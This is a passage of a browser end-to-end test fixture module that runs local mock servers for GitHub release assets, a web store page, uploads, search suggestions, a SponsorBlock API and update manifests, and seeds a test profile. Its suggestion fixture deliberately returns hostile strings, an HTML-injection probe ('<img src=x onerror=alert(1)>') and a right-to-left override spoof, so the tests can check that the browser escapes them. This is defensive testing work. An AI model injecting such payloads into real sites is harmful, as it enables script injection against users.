 * redirect's address. Every request is logged with its host. */
export const githubMarket = { owner: "e2e-owner", repo: "e2e-market", dir: null, assets: null, hops: 0, location: null, log: [] };
/** The hosts `githubMarket` answers for. */
export const githubHosts = ["raw.githubusercontent.com", "github.com", "release-assets.githubusercontent.com"];
/** The query GitHub's asset addresses carry in place of a signature. */
export const signedQuery = "sig=e2e-signed-query-never-shown";

/** Answers a request for one of `githubHosts`; false for any other host. */
function githubAnswer(req, res, url) {
  const host = req.headers.host;
  if (!githubHosts.includes(host)) return false;
  githubMarket.log.push({ host, path: url.pathname, headers: req.headers });
  const plain = (name) => /^[A-Za-z0-9._-]+$/.test(name) && name !== "." && name !== "..";
  const read = (dir, ...names) => {
    if (!dir || !names.every(plain)) return null;
    try {
      return readFileSync(join(dir, ...names));
    } catch {
      return null;
    }
  };
  const redirect = (location) => {
    res.writeHead(302, { location });
    res.end();
  };
  const asset = (hops, tag, file) => `https://release-assets.githubusercontent.com/hop/${hops}/${tag}/${file}?${signedQuery}`;
  const repo = `/${githubMarket.owner}/${githubMarket.repo}`;
  let body = null;
  if (host === "raw.githubusercontent.com" && url.pathname.startsWith(`${repo}/HEAD/`)) {
    body = read(githubMarket.dir, url.pathname.slice(`${repo}/HEAD/`.length));
  } else if (host === "github.com" && url.pathname.startsWith(`${repo}/releases/download/`)) {
    const [tag, file, ...rest] = url.pathname.slice(`${repo}/releases/download/`.length).split("/");
    // Only the asset named after its release's tag exists, as marketmaker attaches it.
    if (rest.length === 0 && file === `${tag}.nlplugin` && read(githubMarket.assets, tag, file)) {
      redirect(githubMarket.location ?? asset(githubMarket.hops, tag, file));
      return true;
    }
  } else if (host === "release-assets.githubusercontent.com" && url.pathname.startsWith("/hop/")) {
    const [hops, tag, file] = url.pathname.slice("/hop/".length).split("/");
    if (url.search === `?${signedQuery}` && Number(hops) > 0) {
      redirect(asset(Number(hops) - 1, tag, file));
      return true;
    }
    if (url.search === `?${signedQuery}`) body = read(githubMarket.assets, tag, file);
  }
  res.writeHead(body ? 200 : 404, body ? { "content-type": "application/octet-stream" } : {});
  res.end(body ?? undefined);
  return true;
}
/** The host the upload menu's links name; mapped to the HTTPS fixture (lib/harness.mjs). */
export const uploadHost = "uploads.e2e.example";
/** The site the capabilities fixture may redirect from, mapped to the HTTP fixture, and
 * the fixed https address on another site it redirects to, whose host is mapped to the
 * HTTPS fixture (lib/harness.mjs; the fixture's manifest and rules name both). The two
 * are different sites: a redirect within one site needs no `page.redirect`. */
export const redirectFrom = "redirect-from.example";
export const redirectLanding = "https://redirect-landing.example/e2e-landing";
/** Requests for the upload menu's files: path and headers. */
export const uploadLog = [];
const escapeHtml = (t) => t.replace(/[&<>"']/g, (c) => `&#${c.charCodeAt(0)};`);
let certDir = null;
export let secure = null;
let secureServer = null;
export let spki = null;
export let certFingerprint = null;
export let certProblem = "";

/** Starts the fixture servers; the HTTPS one only if openssl can make its certificate. */
export async function startFixtures() {
  server.on("connection", (socket) => connections.push({ socket, at: Date.now(), requests: 0 }));
  await new Promise((r) => server.listen(0, "127.0.0.1", r));
  origin = `http://127.0.0.1:${server.address().port}`;
  cardOrigin = `http://localhost:${server.address().port}`;
  loginUrl = `${origin}/login.html`;
  filterListSource = `${origin}/filter-lists`;
  scriptletSource = `${origin}/scriptlets|${scriptletPath}=${createHash("sha256").update(scriptletModule).digest("hex")}`;
  await new Promise((r) => sponsorServer.listen(0, "127.0.0.1", r));
  sponsorApi = `http://127.0.0.1:${sponsorServer.address().port}`;
  await new Promise((r) => updateServer.listen(0, "127.0.0.1", r));
  updateFixture.url = `http://127.0.0.1:${updateServer.address().port}/updates/releases.json`;
  certDir = mkdtempSync(join(tmpdir(), "browser-e2e-cert-"));
  try {
    execFileSync("openssl", ["req", "-x509", "-newkey", "ec", "-pkeyopt", "ec_paramgen_curve:prime256v1", "-nodes",
      "-keyout", join(certDir, "key.pem"), "-out", join(certDir, "cert.pem"), "-days", "1",
      "-subj", "/CN=127.0.0.1", "-addext", "subjectAltName=IP:127.0.0.1"], { stdio: "ignore" });
    const cert = readFileSync(join(certDir, "cert.pem"));
    spki = createHash("sha256").update(createPublicKey(cert).export({ type: "spki", format: "der" })).digest("base64");
    certFingerprint = new X509Certificate(cert).fingerprint256;
    secureServer = createSecureServer({ key: readFileSync(join(certDir, "key.pem")), cert }, (req, res) => {
      const url = new URL(req.url, "https://127.0.0.1");
      // DuckDuckGo's hosts resolve here (lib/harness.mjs): Search's results pages
      // (lib/ddg-fixture.mjs, checks/search-skin.mjs).
      if (ddgAnswer(req, res, url)) return;
      // So do the hosts of the sources Search's card asks (lib/sources-fixture.mjs).
      if (sourcesAnswer(req, res, url)) return;
      // GitHub's hosts resolve here too (lib/harness.mjs): a marketplace whose packages
      // are release assets (`githubMarket`, checks/marketplaces.mjs).
      if (githubAnswer(req, res, url)) return;
      if (url.pathname.startsWith("/marketplace/")) {
        const path = url.pathname.slice("/marketplace/".length);
        marketplace.log.push({ path, headers: req.headers });
        if (marketplace.redirects.has(path)) {
          res.writeHead(302, { location: `${secure}/marketplace/${marketplace.redirects.get(path)}` });
          res.end();
          return;
        }
        const segments = path.split("/");
        let body = marketplace.overrides.get(path) ?? null;
        if (!body && marketplace.dir && path && segments.every((s) => s && s !== "." && s !== "..")) {
          try {
            body = readFileSync(join(marketplace.dir, ...segments));
          } catch {
            body = null;
          }
        }
        res.writeHead(body ? 200 : 404, body ? { "content-type": "application/octet-stream" } : {});
        res.end(body ?? undefined);
        return;
      }
      // The Chrome Web Store's address resolves here (lib/harness.mjs): a detail page
      // whose first script, and an about:blank frame it adds, record which of
      // Chromium's store bindings the page got, then the store's buttons
      // (`storeMarkup`; checks/security.mjs).
      if (req.headers.host === "chromewebstore.google.com" && url.pathname.startsWith("/detail/")) {
        res.writeHead(200, { "content-type": "text/html" });
        res.end(`<!doctype html><title>Store fixture</title><script>
          const kinds = (w) => ({ webstorePrivate: typeof w.chrome?.webstorePrivate, management: typeof w.chrome?.management, runtime: typeof w.chrome?.runtime });
          const frame = document.createElement("iframe");
          document.documentElement.append(frame);
          window.storeBindings = { page: kinds(window), frame: kinds(frame.contentWindow) };
        </script><p>store fixture${storeMarkup}`);
        return;
      }
      // Files for the upload menu's "From a link" (checks/files.mjs).
      if (url.pathname.startsWith("/upload/")) {
        const what = url.pathname.slice("/upload/".length);
        uploadLog.push({ what, headers: req.headers });
        const answers = {
          // A cookie for the upload host, which the menu's requests must never send back.
          "set-cookie": [200, { "content-type": "text/html", "set-cookie": "upload-session=secret; Path=/; Secure; SameSite=None; Max-Age=3600" }, "<!doctype html><title>Upload Cookie</title>"],
          report: [200, { "content-type": "text/plain", "content-disposition": 'attachment; filename="linked report.txt"' }, "linked content"],
          photo: [200, { "content-type": "image/png" }, "png bytes"],
          archive: [200, { "content-type": "application/zip", "content-disposition": 'attachment; filename="linked.zip"' }, "zip bytes"],
          redirect: [302, { location: "/upload/report" }, ""],
          "to-http": [302, { location: `http://${uploadHost}/upload/report` }, ""],
          "to-local": [302, { location: `https://127.0.0.1:${secureServer.address().port}/upload/report` }, ""],
          missing: [404, {}, ""],
        };
        if (what === "huge") {
          // Announces more than the menu takes; the body never comes.
          res.writeHead(200, { "content-type": "text/plain", "content-length": String(200 * 1024 * 1024) });
          res.write("x");
          setTimeout(() => res.destroy(), 2000);
          return;
        }
        const [status, head, body] = answers[what] ?? answers.missing;
        res.writeHead(status, head);
        res.end(body);
        return;
      }
      if (url.pathname === "/e2e-landing") {
        res.writeHead(200, { "content-type": "text/html" });
        res.end(`<!doctype html><title>Fixture Redirect Landing</title><p>landed`);
        return;
      }
      const q = url.searchParams.get("q") ?? "";
      if (url.pathname === "/search") {
        res.writeHead(200, { "content-type": "text/html" });
        res.end(`<!doctype html><title>Results: ${escapeHtml(q)}</title><p>results</p>`);
        return;
      }
      if (url.pathname !== "/suggest") {
        res.writeHead(404);
        res.end();
        return;
      }
      suggestLog.push({ q, headers: req.headers });
      // A cookie the browser must neither store nor send back.
      const head = { "content-type": "application/x-suggestions+json", "set-cookie": "tracker=1; Path=/; Secure; SameSite=None; Max-Age=3600" };
      const answers = {
        huge: JSON.stringify([q, ["x".repeat(100 * 1024)]]),
        broken: `)]}'\n${JSON.stringify([q, ["a"]])}`,
        hostile: JSON.stringify([q, ["\u202eevil", "<img src=x onerror=alert(1)>", "fine one", "evil"]]),
      };
      res.writeHead(200, head);
      res.end(answers[q] ?? JSON.stringify([q, [`${q} one`, `${q} two`]]));
    });
    await new Promise((r) => secureServer.listen(0, "127.0.0.1", r));
    secure = `https://127.0.0.1:${secureServer.address().port}`;
  } catch (e) {
    certProblem = `cannot create the HTTPS fixture (openssl is needed): ${e.message}`;
  }
}

// A fake SponsorBlock (checks/sponsorblock.mjs): the browser's lookups go to `sponsorApi`
// (--sponsorblock-api) and the watch pages of `sponsorVideoHost` count as YouTube's
// (--sponsorblock-video-host); both switches are accepted on throwaway profiles only.
// The same server serves the API on 127.0.0.1 and, by the Host header, the watch page
// and its media on the video host. Every API request is logged with its headers.
export const sponsorVideoHost = "sponsorblock.localhost";
/** Video ids of the watch pages and their segments; every answer adds a decoy video. */
export const sponsorVideos = {
  sbVideoAAAA: [
    { segment: [2, 12], UUID: "a-sponsor", category: "sponsor", actionType: "skip", videoDuration: 30 },
    { segment: [14, 16], UUID: "a-mute", category: "sponsor", actionType: "mute", videoDuration: 30 },
    { segment: [20, 25], UUID: "a-selfpromo", category: "selfpromo", actionType: "skip", videoDuration: 30 },
  ],
  sbVideoBBBB: [{ segment: [3, 15], UUID: "b-sponsor", category: "sponsor", actionType: "skip", videoDuration: 30 }],
  // A whole video of one category (a label, no times) and its highlight.
  sbVideoCCCC: [
    { segment: [0, 0], UUID: "c-full", category: "exclusive_access", actionType: "full", videoDuration: 30 },
    { segment: [20, 20], UUID: "c-poi", category: "poi_highlight", actionType: "poi", videoDuration: 30 },
  ],
};
export const sponsorLog = [];
export let sponsorApi = null;
export const sha256 = (text) => createHash("sha256").update(text).digest("hex");
/** 30 s of silence, 8 kHz, 8-bit mono WAV: a medium every Chromium build plays and seeks. */
const sponsorMedia = (() => {
  const rate = 8000, samples = rate * 30;
  const head = Buffer.alloc(44);
  head.write("RIFF", 0); head.writeUInt32LE(36 + samples, 4); head.write("WAVE", 8);
  head.write("fmt ", 12); head.writeUInt32LE(16, 16); head.writeUInt16LE(1, 20); head.writeUInt16LE(1, 22);
  head.writeUInt32LE(rate, 24); head.writeUInt32LE(rate, 28); head.writeUInt16LE(1, 32); head.writeUInt16LE(8, 34);
  head.write("data", 36); head.writeUInt32LE(samples, 40);
  return Buffer.concat([head, Buffer.alloc(samples, 128)]);
})();
// A watch page shaped like YouTube's player where the page script looks (media/player.js,
// SELECTORS): `#movie_player` around the video, the progress bar in `.ytp-chrome-bottom`
// with a progress list inside, and the `ytp-autohide` and `ad-showing` classes the checks
// set. The bar is 600 px wide at a known place, so segments' positions can be measured.
const sponsorWatchPage = `<!doctype html><title>sponsorblock watch</title>
<style>
  body { margin: 0; background: #0f0f0f; }
  #movie_player { position: relative; width: 640px; height: 360px; margin: 20px; overflow: hidden; background: #000; }
  #movie_player video { width: 100%; height: 100%; }
  .ytp-chrome-bottom { position: absolute; left: 20px; right: 20px; bottom: 0; height: 48px; }
  .ytp-progress-bar-container { position: absolute; left: 0; right: 0; top: -5px; height: 5px; }
  .ytp-progress-bar { position: relative; height: 100%; }
  .ytp-progress-list { position: absolute; left: 0; right: 0; bottom: 0; height: 3px; background: rgba(255,255,255,.2); }
</style>
<div id="movie_player" class="html5-video-player">
  <video id="v" class="html5-main-video" src="/media.wav" muted preload="auto"></video>
  <div class="ytp-chrome-bottom"><div class="ytp-progress-bar-container"><div class="ytp-progress-bar">
    <div class="ytp-chapters-container"><div class="ytp-progress-list"></div></div>
  </div></div></div>
</div>`;
const sponsorServer = createServer((req, res) => {
  const [path, query = ""] = req.url.split("?");
  const host = (req.headers.host ?? "").split(":")[0];
  if (host === sponsorVideoHost) {
    if (path === "/watch") {
      res.writeHead(200, { "content-type": "text/html", "cache-control": "no-store", "set-cookie": "yt=secret; Path=/" });
      // `bare=1`: a watch page without YouTube's player around the video.
      res.end(/(^|&)bare=1(&|$)/.test(query)
        ? `<!doctype html><title>sponsorblock bare</title><video id="v" src="/media.wav" muted preload="auto"></video>`
        : sponsorWatchPage);
      return;
    }
    if (path === "/media.wav") {
      const range = /^bytes=(\d+)-(\d*)$/.exec(req.headers.range ?? "");
      const start = range ? Number(range[1]) : 0;
      const end = range && range[2] ? Math.min(Number(range[2]), sponsorMedia.length - 1) : sponsorMedia.length - 1;
      res.writeHead(range ? 206 : 200, {
        "content-type": "audio/wav", "accept-ranges": "bytes", "content-length": end - start + 1,
        ...(range ? { "content-range": `bytes ${start}-${end}/${sponsorMedia.length}` } : {}),
      });
      res.end(sponsorMedia.subarray(start, end + 1));
      return;
    }
    res.writeHead(404);
    res.end();
    return;
  }
  sponsorLog.push({ host: req.headers.host, path, query, headers: req.headers });
  const prefix = /^\/api\/skipSegments\/([0-9a-f]+)$/.exec(path)?.[1];
  const videos = prefix
    ? Object.entries(sponsorVideos).filter(([id]) => sha256(id).startsWith(prefix))
    : [];
  if (!videos.length) {
    res.writeHead(404, { "content-type": "text/plain" });
    res.end("Not Found");
    return;
  }
  // Another video sharing the prefix, as the real API answers: never to be skipped.
  const decoy = { videoID: "decoyDecoy1", segments: [{ segment: [0, 29], UUID: "decoy", category: "sponsor", actionType: "skip", videoDuration: 30 }] };
  res.writeHead(200, { "content-type": "application/json" });
  res.end(JSON.stringify([decoy, ...videos.map(([videoID, segments]) => ({ videoID, segments }))]));
});

// The release manifest of the update check (checks/updates.mjs), at `updateFixture.url`
// and its signature at the same URL with `.sig` added; only launches given
// --test-update-check (throwaway profiles only) ask for it. `served` is the manifest and
// signature to answer with (404 while null), as a pair: the signature request gets the
// one that went with the last manifest request, so a pair is never mixed. Every request
// is logged with its headers and the name of what was served.
export const updateFixture = { url: null, served: null, log: [] };
let updatePendingSignature = null;
const updateServer = createServer((req, res) => {
  const served = updateFixture.served;
  if (req.url === "/updates/releases.json" && served) {
    updateFixture.log.push({ path: req.url, name: served.name, headers: req.headers });
    updatePendingSignature = served;
    res.writeHead(200, { "content-type": "application/json" });
    res.end(served.manifest);
    return;
  }
  if (req.url === "/updates/releases.json.sig" && updatePendingSignature) {
    updateFixture.log.push({ path: req.url, name: updatePendingSignature.name, headers: req.headers });
    res.writeHead(200, { "content-type": "application/octet-stream" });
    res.end(updatePendingSignature.signature);
    return;
  }
  updateFixture.log.push({ path: req.url, name: null, headers: req.headers });
  res.writeHead(404);
  res.end();
});

/** Stops the fixture servers and removes the certificate. */
export function stopFixtures() {
  server.close();
  secureServer?.close();
  sponsorServer.close();
  updateServer.close();
  if (certDir) rmSync(certDir, { recursive: true, force: true });
}

// A protected container, which must stay locked; the data of a deleted container (id 99),
// which the browser must remove at start; the data of container 42, which nothing
// defines or deleted (as after settings that could not be read), which must stay;
// "container-07", which is not a name the browser gives; and the old layout.
export function seedProfile(profile) {
  writeFileSync(join(profile, "settings.json"), JSON.stringify({
    containers: [{ id: 7, name: "Bank", color: "green", keyring: lockedKeyring }],
    deleted_containers: [99],
    // Past the first-run flow, which checks/onboarding.mjs walks on profiles of its own.
    onboarded: true,
  }));
  mkdirSync(join(profile, "container-99"));
  writeFileSync(join(profile, "container-99", "Cookies"), "cookies of a deleted container");
  mkdirSync(join(profile, "container-42"));
  writeFileSync(join(profile, "container-42", "Cookies"), "cookies of an undefined container");
  mkdirSync(join(profile, "container-07"));
  // The layout before containers moved to the root: an empty directory, as CEF left
  // them, which goes, and one with data, which moves to container-41.
  mkdirSync(join(profile, "containers", "8"), { recursive: true });
  mkdirSync(join(profile, "containers", "41"));
  writeFileSync(join(profile, "containers", "41", "Cookies"), "cookies of a container kept in the old place");
  // The default lists, stored and fresh: the browser compiles them and downloads nothing.
  mkdirSync(join(profile, "filter-lists"));
  writeFileSync(join(profile, "filter-lists", "easylist.txt"), filterList());
  writeFileSync(join(profile, "filter-lists", "easyprivacy.txt"), filterList().replace("end-to-end test list", "second list"));
  writeFileSync(join(profile, "filter-lists", "phishing-filter.txt"), threatList());
  // uBlock Origin's lists, off until scriptlets are turned on, which turns them on: a
  // trusted scriptlet from Quick fixes. Stored and fresh, but a stored copy may not use
  // trusted scriptlets, so turning scriptlets on downloads them again from the fixture.
  for (const [name, text] of Object.entries(ublockLists)) writeFileSync(join(profile, "filter-lists", name), text);
}
